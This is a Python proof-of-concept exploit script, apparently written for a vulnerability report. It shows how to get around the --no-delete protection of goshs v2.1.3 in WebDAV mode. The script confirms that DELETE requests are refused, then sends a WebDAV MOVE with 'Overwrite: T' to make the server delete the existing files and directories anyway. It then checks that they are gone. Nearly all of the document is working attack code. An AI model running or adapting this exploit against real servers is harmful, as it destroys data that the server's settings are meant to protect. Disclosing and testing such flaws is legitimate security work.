#!/usr/bin/env python3
"""goshs v2.1.3 --webdav --no-delete bypass: WebDAV MOVE/COPY with
'Overwrite: T' makes x/net/webdav call RemoveAll() on the existing destination,
deleting files/directories although DELETE is refused (403).
Usage: python3 -I proof.py http://127.0.0.1:8000 [webdav_base_url]
(WebDAV URL defaults to the same host with port+1, i.e. 8001.)"""
import sys, uuid, urllib.request, urllib.error, urllib.parse

def req(method, url, data=None, headers=None):
    r = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

def fail(msg):
    print("FAIL:", msg); print("PROOF: FAILED"); sys.exit(1)

def main():
    if len(sys.argv) < 2:
        fail("usage: proof.py http://127.0.0.1:8000 [webdav_url]")
    web = sys.argv[1].rstrip("/")
    if len(sys.argv) > 2:
        dav = sys.argv[2].rstrip("/")
    else:
        u = urllib.parse.urlsplit(web)
        dav = "%s://%s:%d" % (u.scheme, u.hostname, (u.port or 80) + 1)
    tag = uuid.uuid4().hex[:8]
    secret = b"precious-content-" + tag.encode()

    # --- setup: an ordinary (unauthenticated) user uploads files; uploads are allowed
    vfile = "/victim_%s.txt" % tag
    s, _ = req("PUT", web + vfile, data=secret)
    if s not in (200, 201): fail("upload via HTTP PUT failed: %d" % s)
    vdir = "/victimdir_%s" % tag
    s, _ = req("MKCOL", dav + vdir + "/")
    if s != 201: fail("MKCOL victim dir failed: %d" % s)
    for i in range(3):
        s, _ = req("PUT", web + "%s/f%d.txt" % (vdir, i), data=secret)
        if s not in (200, 201): fail("upload into dir failed: %d" % s)
    s, body = req("GET", web + vfile)
    if s != 200 or body != secret: fail("victim file not readable after upload")
    print("[setup] created %s and %s/f0..f2.txt" % (vfile, vdir))

    # --- control: --no-delete refuses DELETE on both the web port and WebDAV
    s1, _ = req("DELETE", dav + vfile)
    s2, _ = req("DELETE", dav + vdir + "/")
    s3, _ = req("DELETE", web + vfile)
    sg, body = req("GET", web + vfile)
    sd, _ = req("GET", web + "%s/f0.txt" % vdir)
    print("[control] WebDAV DELETE file=%d dir=%d, HTTP DELETE=%d; file still there=%s, dir file still there=%s"
          % (s1, s2, s3, sg == 200 and body == secret, sd == 200))
    if s1 != 403 or s2 != 403 or s3 < 400 or sg != 200 or body != secret or sd != 200:
        fail("control did not hold (server not running with --no-delete?)")

    # --- gap: MOVE an empty collection onto the existing file / dir with Overwrite: T
    ok = True
    for target in (vfile, vdir + "/"):
        empty = "/empty_%s_%s/" % (tag, uuid.uuid4().hex[:4])
        s, _ = req("MKCOL", dav + empty)
        if s != 201: fail("MKCOL empty failed: %d" % s)
        s, _ = req("MOVE", dav + empty, headers={"Destination": dav + target, "Overwrite": "T"})
        print("[gap] MOVE %s -> %s (Overwrite: T) => %d" % (empty, target, s))
        if s not in (201, 204): ok = False

    s, body = req("GET", dav + vfile)
    file_gone = not (s == 200 and body == secret)
    s, body = req("PROPFIND", dav + vfile, headers={"Depth": "0"})
    is_collection = b"collection" in body
    dir_files_gone = all(req("GET", web + "%s/f%d.txt" % (vdir, i))[0] == 404 for i in range(3))
    print("[gap] %s content destroyed=%s (now an empty collection=%s); %s/f0..f2.txt destroyed=%s"
          % (vfile, file_gone, is_collection, vdir, dir_files_gone))
    if ok and file_gone and dir_files_gone:
        print("PROOF: OK"); sys.exit(0)
    fail("gap not demonstrated")

if __name__ == "__main__":
    main()
